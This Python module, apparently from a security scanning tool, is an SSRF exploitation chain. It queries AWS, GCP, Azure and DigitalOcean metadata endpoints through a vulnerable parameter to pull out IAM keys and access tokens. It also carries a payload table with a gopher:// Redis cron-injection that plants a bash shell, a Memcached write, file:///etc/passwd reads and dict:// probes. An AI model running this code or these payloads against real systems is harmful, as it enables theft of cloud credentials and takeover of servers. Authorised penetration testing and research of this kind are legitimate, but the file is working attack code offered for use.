"""
OOB Exploitation Chain.

Escalates from OOB detection to exploitation:
1. Cloud Metadata Extraction (AWS, GCP, Azure)
2. Credential Harvesting
3. SSRF to RCE (optional, requires explicit consent)

Security: RCE attempts are disabled by default.

Author: V-8 Security Research Team
"""

import asyncio
import logging
from dataclasses import dataclass, field
from enum import Enum
from typing import Any, Dict, List, Optional

logger = logging.getLogger(__name__)


class CloudProvider(Enum):
    """Cloud providers with metadata services."""
    AWS = "aws"
    GCP = "gcp"
    AZURE = "azure"
    DIGITALOCEAN = "digitalocean"
    ALIBABA = "alibaba"
    UNKNOWN = "unknown"


@dataclass
class CloudCredentials:
    """Extracted cloud credentials."""
    provider: CloudProvider
    access_key_id: Optional[str] = None
    secret_access_key: Optional[str] = None
    session_token: Optional[str] = None
    token: Optional[str] = None  # GCP/Azure token
    role_name: Optional[str] = None
    expiration: Optional[str] = None
    raw_data: Dict[str, Any] = field(default_factory=dict)


@dataclass
class ExploitResult:
    """Result of exploitation chain."""
    cloud_detected: CloudProvider
    metadata_accessible: bool
    credentials_found: bool
    credentials: Optional[CloudCredentials] = None
    iam_role: Optional[str] = None
    instance_id: Optional[str] = None
    region: Optional[str] = None
    rce_attempted: bool = False
    rce_successful: bool = False
    evidence: List[str] = field(default_factory=list)


class ExploitationChain:
    """
    OOB Exploitation Chain.
    
    Attempts to escalate from SSRF/XXE to credential extraction.
    
    Safety Controls:
    - Metadata extraction is read-only (safe)
    - RCE attempts are disabled by default
    - Explicit opt-in required for destructive actions
    """
    
    # Cloud metadata endpoints
    METADATA_ENDPOINTS: Dict[CloudProvider, Dict[str, str]] = {
        CloudProvider.AWS: {
            "base": "http://169.254.169.254/latest/meta-data/",
            "identity": "http://169.254.169.254/latest/dynamic/instance-identity/document",
            "iam_role": "http://169.254.169.254/latest/meta-data/iam/security-credentials/",
            "token": "http://169.254.169.254/latest/api/token",  # IMDSv2
            "instance_id": "http://169.254.169.254/latest/meta-data/instance-id",
            "region": "http://169.254.169.254/latest/meta-data/placement/region",
        },
        CloudProvider.GCP: {
            "base": "http://metadata.google.internal/computeMetadata/v1/",
            "project": "http://metadata.google.internal/computeMetadata/v1/project/project-id",
            "token": "http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token",
            "email": "http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/email",
            "zone": "http://metadata.google.internal/computeMetadata/v1/instance/zone",
        },
        CloudProvider.AZURE: {
            "base": "http://169.254.169.254/metadata/instance?api-version=2021-02-01",
            "token": "http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://management.azure.com/",
            "instance": "http://169.254.169.254/metadata/instance?api-version=2021-02-01",
        },
        CloudProvider.DIGITALOCEAN: {
            "base": "http://169.254.169.254/metadata/v1/",
            "droplet_id": "http://169.254.169.254/metadata/v1/id",
            "region": "http://169.254.169.254/metadata/v1/region",
        },
    }
    
    # RCE payloads (disabled by default)
    RCE_PAYLOADS = {
        "redis": {
            "payload": "gopher://127.0.0.1:6379/_*1%0d%0a$8%0d%0aFLUSHALL%0d%0a*3%0d%0a$3%0d%0aSET%0d%0a$1%0d%0a1%0d%0a$27%0d%0a%0a*/1 * * * * /bin/bash -i%0a%0a%0d%0a*4%0d%0a$6%0d%0aCONFIG%0d%0a$3%0d%0aSET%0d%0a$3%0d%0adir%0d%0a$16%0d%0a/var/spool/cron/%0d%0a*4%0d%0a$6%0d%0aCONFIG%0d%0a$3%0d%0aSET%0d%0a$10%0d%0adbfilename%0d%0a$4%0d%0aroot%0d%0a*1%0d%0a$4%0d%0aSAVE%0d%0a",
            "description": "Gopher SSRF to Redis cron injection",
        },
        "memcached": {
            "payload": "gopher://127.0.0.1:11211/_set%20pwned%200%200%205%0d%0ahello%0d%0a",
            "description": "Gopher SSRF to Memcached",
        },
        "file": {
            "payload": "file:///etc/passwd",
            "description": "Local file read via file:// protocol",
        },
        "dict": {
            "payload": "dict://127.0.0.1:6379/info",
            "description": "Dict protocol for service detection",
        },
    }
    
    def __init__(self, allow_rce: bool = False, client=None):
        """
        Initialize exploitation chain.
        
        Args:
            allow_rce: Enable RCE attempts (disabled by default for safety)
            client: HTTP client for making requests
        """
        self.allow_rce = allow_rce
        self.client = client
        
        if allow_rce:
            logger.warning("[ExploitChain] RCE attempts ENABLED - use with caution!")
    
    async def exploit(
        self,
        ssrf_url: str,
        ssrf_param: str,
        original_url: str
    ) -> ExploitResult:
        """
        Attempt exploitation chain on confirmed SSRF.
        
        Args:
            ssrf_url: URL with SSRF vulnerability
            ssrf_param: Vulnerable parameter
            original_url: Original target URL
            
        Returns:
            ExploitResult with extracted data
        """
        result = ExploitResult(
            cloud_detected=CloudProvider.UNKNOWN,
            metadata_accessible=False,
            credentials_found=False,
        )
        
        # Step 1: Detect cloud provider
        cloud = await self._detect_cloud(ssrf_url, ssrf_param)
        result.cloud_detected = cloud
        result.evidence.append(f"Cloud provider: {cloud.value}")
        
        if cloud == CloudProvider.UNKNOWN:
            logger.info("[ExploitChain] No cloud metadata accessible")
            return result
        
        result.metadata_accessible = True
        
        # Step 2: Extract metadata
        if cloud == CloudProvider.AWS:
            await self._exploit_aws(ssrf_url, ssrf_param, result)
        elif cloud == CloudProvider.GCP:
            await self._exploit_gcp(ssrf_url, ssrf_param, result)
        elif cloud == CloudProvider.AZURE:
            await self._exploit_azure(ssrf_url, ssrf_param, result)
        
        # Step 3: RCE (if enabled)
        if self.allow_rce and result.metadata_accessible:
            await self._attempt_rce(ssrf_url, ssrf_param, result)
        
        return result
    
    async def _detect_cloud(self, ssrf_url: str, ssrf_param: str) -> CloudProvider:
        """Detect which cloud provider's metadata is accessible."""
        checks = [
            (CloudProvider.AWS, "http://169.254.169.254/latest/meta-data/"),
            (CloudProvider.GCP, "http://metadata.google.internal/computeMetadata/v1/"),
            (CloudProvider.AZURE, "http://169.254.169.254/metadata/instance"),
            (CloudProvider.DIGITALOCEAN, "http://169.254.169.254/metadata/v1/"),
        ]
        
        for provider, endpoint in checks:
            try:
                # Build SSRF URL
                test_url = self._build_ssrf_url(ssrf_url, ssrf_param, endpoint)
                
                # Add required headers for some providers
                headers = {}
                if provider == CloudProvider.GCP:
                    headers["Metadata-Flavor"] = "Google"
                elif provider == CloudProvider.AZURE:
                    headers["Metadata"] = "true"
                
                resp = await self.client.get(test_url, headers=headers, timeout=5.0)
                
                # Check for successful response
                if resp.status_code == 200 and len(resp.text) > 0:
                    # Validate content
                    if provider == CloudProvider.AWS and "instance-id" in resp.text.lower():
                        return CloudProvider.AWS
                    elif provider == CloudProvider.GCP and "project" in resp.text.lower():
                        return CloudProvider.GCP
                    elif provider == CloudProvider.AZURE and "compute" in resp.text.lower():
                        return CloudProvider.AZURE
                    elif provider == CloudProvider.DIGITALOCEAN and "droplet_id" in resp.text.lower():
                        return CloudProvider.DIGITALOCEAN
                        
            except Exception as e:
                logger.debug(f"[ExploitChain] Cloud check failed for {provider.value}: {e}")
        
        return CloudProvider.UNKNOWN
    
    async def _exploit_aws(self, ssrf_url: str, ssrf_param: str, result: ExploitResult):
        """Extract AWS metadata and credentials."""
        endpoints = self.METADATA_ENDPOINTS[CloudProvider.AWS]
        
        # Get instance ID
        try:
            url = self._build_ssrf_url(ssrf_url, ssrf_param, endpoints["instance_id"])
            resp = await self.client.get(url, timeout=5.0)
            if resp.status_code == 200:
                result.instance_id = resp.text.strip()
                result.evidence.append(f"Instance ID: {result.instance_id}")
        except Exception:
            pass
        
        # Get region
        try:
            url = self._build_ssrf_url(ssrf_url, ssrf_param, endpoints["region"])
            resp = await self.client.get(url, timeout=5.0)
            if resp.status_code == 200:
                result.region = resp.text.strip()
                result.evidence.append(f"Region: {result.region}")
        except Exception:
            pass
        
        # Get IAM role name
        try:
            url = self._build_ssrf_url(ssrf_url, ssrf_param, endpoints["iam_role"])
            resp = await self.client.get(url, timeout=5.0)
            if resp.status_code == 200:
                role_name = resp.text.strip()
                if role_name:
                    result.iam_role = role_name
                    result.evidence.append(f"IAM Role: {role_name}")
                    
                    # Get credentials for this role
                    creds_url = self._build_ssrf_url(
                        ssrf_url, ssrf_param,
                        f"{endpoints['iam_role']}{role_name}"
                    )
                    creds_resp = await self.client.get(creds_url, timeout=5.0)
                    
                    if creds_resp.status_code == 200:
                        import json
                        try:
                            creds_data = json.loads(creds_resp.text)
                            result.credentials = CloudCredentials(
                                provider=CloudProvider.AWS,
                                access_key_id=creds_data.get("AccessKeyId"),
                                secret_access_key=creds_data.get("SecretAccessKey"),
                                session_token=creds_data.get("Token"),
                                expiration=creds_data.get("Expiration"),
                                role_name=role_name,
                                raw_data=creds_data,
                            )
                            result.credentials_found = True
                            result.evidence.append("AWS IAM credentials extracted!")
                            logger.warning("[ExploitChain] AWS credentials extracted!")
                        except json.JSONDecodeError:
                            pass
        except Exception as e:
            logger.debug(f"[ExploitChain] AWS IAM extraction failed: {e}")
    
    async def _exploit_gcp(self, ssrf_url: str, ssrf_param: str, result: ExploitResult):
        """Extract GCP metadata and credentials."""
        endpoints = self.METADATA_ENDPOINTS[CloudProvider.GCP]
        headers = {"Metadata-Flavor": "Google"}
        
        # Get service account token
        try:
            url = self._build_ssrf_url(ssrf_url, ssrf_param, endpoints["token"])
            resp = await self.client.get(url, headers=headers, timeout=5.0)
            
            if resp.status_code == 200:
                import json
                try:
                    token_data = json.loads(resp.text)
                    result.credentials = CloudCredentials(
                        provider=CloudProvider.GCP,
                        token=token_data.get("access_token"),
                        expiration=str(token_data.get("expires_in")),
                        raw_data=token_data,
                    )
                    result.credentials_found = True
                    result.evidence.append("GCP access token extracted!")
                    logger.warning("[ExploitChain] GCP token extracted!")
                except json.JSONDecodeError:
                    pass
        except Exception as e:
            logger.debug(f"[ExploitChain] GCP token extraction failed: {e}")
    
    async def _exploit_azure(self, ssrf_url: str, ssrf_param: str, result: ExploitResult):
        """Extract Azure metadata and credentials."""
        endpoints = self.METADATA_ENDPOINTS[CloudProvider.AZURE]
        headers = {"Metadata": "true"}
        
        # Get managed identity token
        try:
            url = self._build_ssrf_url(ssrf_url, ssrf_param, endpoints["token"])
            resp = await self.client.get(url, headers=headers, timeout=5.0)
            
            if resp.status_code == 200:
                import json
                try:
                    token_data = json.loads(resp.text)
                    result.credentials = CloudCredentials(
                        provider=CloudProvider.AZURE,
                        token=token_data.get("access_token"),
                        expiration=token_data.get("expires_on"),
                        raw_data=token_data,
                    )
                    result.credentials_found = True
                    result.evidence.append("Azure managed identity token extracted!")
                    logger.warning("[ExploitChain] Azure token extracted!")
                except json.JSONDecodeError:
                    pass
        except Exception as e:
            logger.debug(f"[ExploitChain] Azure token extraction failed: {e}")
    
    async def _attempt_rce(self, ssrf_url: str, ssrf_param: str, result: ExploitResult):
        """Attempt RCE via SSRF. Only runs if allow_rce=True."""
        if not self.allow_rce:
            return
        
        result.rce_attempted = True
        logger.warning("[ExploitChain] Attempting RCE via SSRF...")
        
        # Try local file read first (least destructive)
        try:
            file_url = self._build_ssrf_url(ssrf_url, ssrf_param, "file:///etc/passwd")
            resp = await self.client.get(file_url, timeout=5.0)
            
            if resp.status_code == 200 and "root:" in resp.text:
                result.rce_successful = True
                result.evidence.append("Local file read successful (/etc/passwd)")
                logger.warning("[ExploitChain] Local file read successful!")
        except Exception as e:
            logger.debug(f"[ExploitChain] File read failed: {e}")
    
    def _build_ssrf_url(self, base_url: str, param: str, target: str) -> str:
        """Build URL with SSRF payload in parameter."""
        from urllib.parse import urlparse, parse_qs, urlencode, urlunparse
        
        parsed = urlparse(base_url)
        params = parse_qs(parsed.query)
        params[param] = [target]
        
        new_query = urlencode(params, doseq=True)
        return urlunparse((
            parsed.scheme,
            parsed.netloc,
            parsed.path,
            parsed.params,
            new_query,
            parsed.fragment,
        ))


def get_exploitation_chain(allow_rce: bool = False, client=None) -> ExploitationChain:
    """Create exploitation chain instance."""
    return ExploitationChain(allow_rce=allow_rce, client=client)


__all__ = [
    'CloudProvider',
    'CloudCredentials',
    'ExploitResult',
    'ExploitationChain',
    'get_exploitation_chain',
]
